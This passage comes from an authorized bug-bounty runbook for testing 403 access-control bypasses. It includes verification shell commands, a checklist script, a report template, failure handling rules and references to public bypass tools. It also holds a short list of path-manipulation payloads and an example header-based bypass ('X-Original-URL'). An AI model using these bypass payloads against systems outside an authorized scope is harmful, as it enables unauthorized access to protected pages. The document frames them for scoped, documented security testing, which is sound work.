  - artifact: `workspace/<target>/reports/403-bypass-summary.md`
  - log: `workspace/<target>/logs/03d-403-bypass.log`

Final checks:

```bash
OUT="$BASE/analyzed/403-bypass"
/usr/bin/find "$OUT" -type f -size 0 -print
/usr/bin/wc -l "$OUT"/{baseline/baseline.tsv,headers/headers.tsv,paths/paths.tsv,methods/methods.tsv,params/params.tsv} 2>/dev/null
/usr/bin/grep -c 'confirmed' "$OUT/confirm/confirm.tsv" 2>/dev/null
/usr/bin/stat -c '%a %n' "$OUT"/confirm/confirm.tsv "$OUT"/wayback/wayback-paths.txt 2>/dev/null
/usr/bin/grep -c '^' "$BASE/logs/03d-403-bypass.log"
```

## Checklist append block

Run once in `fb.1`. It appends the same items used above, so the reviewer can
verify paths.

```bash
BASE="workspace/app.example.com"
[ -f "$BASE/checklist.md" ] || : > "$BASE/checklist.md"

if ! /usr/bin/grep -q '`fb.1`' "$BASE/checklist.md"; then
  /usr/bin/printf '%s\n' \
    '' '## 403 bypass — access-control enforcement' \
    '- [ ] `fb.1` Initialize workspace, confirm authorization, list target paths' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/scope.md`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.2` Capture the baseline status, body size, and denial layer' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/baseline/baseline.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.3` Run the header-trust matrix' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/headers/headers.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.4` Run the path/encoding matrix' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/paths/paths.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.5` Run the method matrix within policy' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/methods/methods.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.6` Run the parameter-handling matrix' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/params/params.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.7` Collect archived and discovered routes, then test the promising ones' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/discovery/summary.md`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.8` Replay every candidate with a clean request and confirm impact' \
    '  - artifact: `workspace/<target>/analyzed/403-bypass/confirm/confirm.tsv`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    '- [ ] `fb.9` Verify artifacts, write the summary, close the phase' \
    '  - artifact: `workspace/<target>/reports/403-bypass-summary.md`' \
    '  - log: `workspace/<target>/logs/03d-403-bypass.log`' \
    >> "$BASE/checklist.md"
fi
```

## Reporting

`reports/403-bypass-summary.md` must be reproducible from local artifacts:

```markdown
# 403 Bypass Summary — <target>

- Program: <program name>, scope entry `<host>`
- Authorization: <policy clause or report reference>
- Baseline: `<path>` returned `403` (<app/WAF/router> denial, `<marker>`)
- Result: bypass confirmed | not confirmed | partially verified
- Primary technique: <section and step id>
- Evidence: `analyzed/403-bypass/<file>` (counts only)

## Confirmed

| # | Path | Request shape | Baseline | Bypass | Protected content reached | Confidence |
| --- | --- | --- | --- | --- | --- | --- |
| 1 | `/admin` | `GET /` + `X-Original-URL: /admin` | 403 | 200 | admin page title | high |

## Candidates (not confirmed)

- <technique> — status delta only, body was a login/error page.

## Non-findings

- `OPTIONS 200` on `/admin` — method advertised, no protected content.
- `200` on `/admin.json` — static file, not the protected route.
- `200` with `X-Cache: HIT` — shared cache, not your access.

## Data handling

- Accounts used: none | `<own test account>`
- Protected data viewed: none | `<count and type only>`
- Cookies, tokens, and bodies: not reproduced in this report
- Raw evidence: `analyzed/403-bypass/` (mode 0600)

## Limitations

- Out-of-scope hosts skipped: ...
- Discovery not permitted by policy: ...
- Wayback CDX blocked or empty: ...
- Write methods skipped: ...
```

Do not include cookies, tokens, response bodies, personal data, or a full copy of
protected content. State severity and confidence only where the evidence supports
it. Submit through the program's channel and keep the local evidence directory
private.

## Failure handling

- Authorization or scope unclear: stop before `fb.2`, leave items unchecked.
- Baseline is not `403`: record the actual status and pick another path; do not
  force a bypass.
- Baseline is a WAF block page: run the matrix, but classify a hit as a WAF-rule
  observation unless protected content is reached.
- All probes error (DNS, TLS, timeout): keep the item unchecked, record the
  reason, and do not fabricate artifacts.
- Rate limit or lockout appears: stop, record the control as working, and do not
  try to evade it.
- Wayback CDX is blocked or empty: record the limitation, continue with manual
  checks, and still write `discovery/summary.md`.
- Content discovery is not permitted: skip it, mark `N/A: policy`, and use
  prior evidence and Wayback only.
- A candidate only works through the proxy: replay with a clean request before
  calling it confirmed.
- A candidate returns `200` but no protected content: record `soft-403` or
  `no-candidate`, not a bypass.
- Any non-zero script exit: keep the item unchecked, log the reason, and do not
  invent rows.
- Confirm a bypass: stop the phase, write the evidence, and report. Do not pivot
  to modifying data or to another account.

## Limitations

- The native matrix is bounded by design. It covers the common header, path,
  method, and parameter classes, not every payload in every public tool.
- Normalization behavior depends on the exact proxy/framework versions; a
  negative result does not prove the route is safe.
- Content discovery is intentionally small. It finds obvious paths, not a full
  asset inventory.
- Wayback data is historical. An archived path may 404 today; test it once and
  record the result.
- Write verbs and state-changing confirmation are policy-gated and often skipped.
- A `200` can be a login page, a WAF challenge, a cached page, or a static file.
  Confirmation requires a protected-content delta, not a status code alone.
- Rate limiting and lockouts are controls that work. Stop when they appear.

## References

Repositories and tool payload sets:

- <https://github.com/iamj0ker/bypass-403>
- <https://github.com/channyein1337/403-bypass/blob/main/403-bypass.py>
- <https://github.com/nico989/B1pass3r>
- <https://github.com/Dheerajmadhukar/4-ZERO-3>
- <https://github.com/ERO-HACK/bypasser-403>
- <https://github.com/Az0x7/vulnerability-Checklist/blob/main/403%20Bypass/403-bypass.md>

Technique and encoding references:

- URL encoding reference: <https://www.w3schools.com/tags/ref_urlencode.ASP>
- RFC 3986, URI generic syntax and normalization:
  <https://www.rfc-editor.org/rfc/rfc3986>
- RFC 7230, HTTP/1.1 message syntax and routing:
  <https://www.rfc-editor.org/rfc/rfc7230>
- Wayback CDX API:
  <https://github.com/internetarchive/wayback/tree/master/wayback-cdx-server>
- ffuf: <https://github.com/ffuf/ffuf>
- dirsearch: <https://github.com/maurosoria/dirsearch>
- feroxbuster: <https://github.com/epi052/feroxbuster>

Path examples worth keeping in a local notes file:

```text
/admin
/admin/
/admin/.
%2e/admin
/admin..;/
/admin%20
/;admin
/;admin/
something;/admin
/admin.json
```
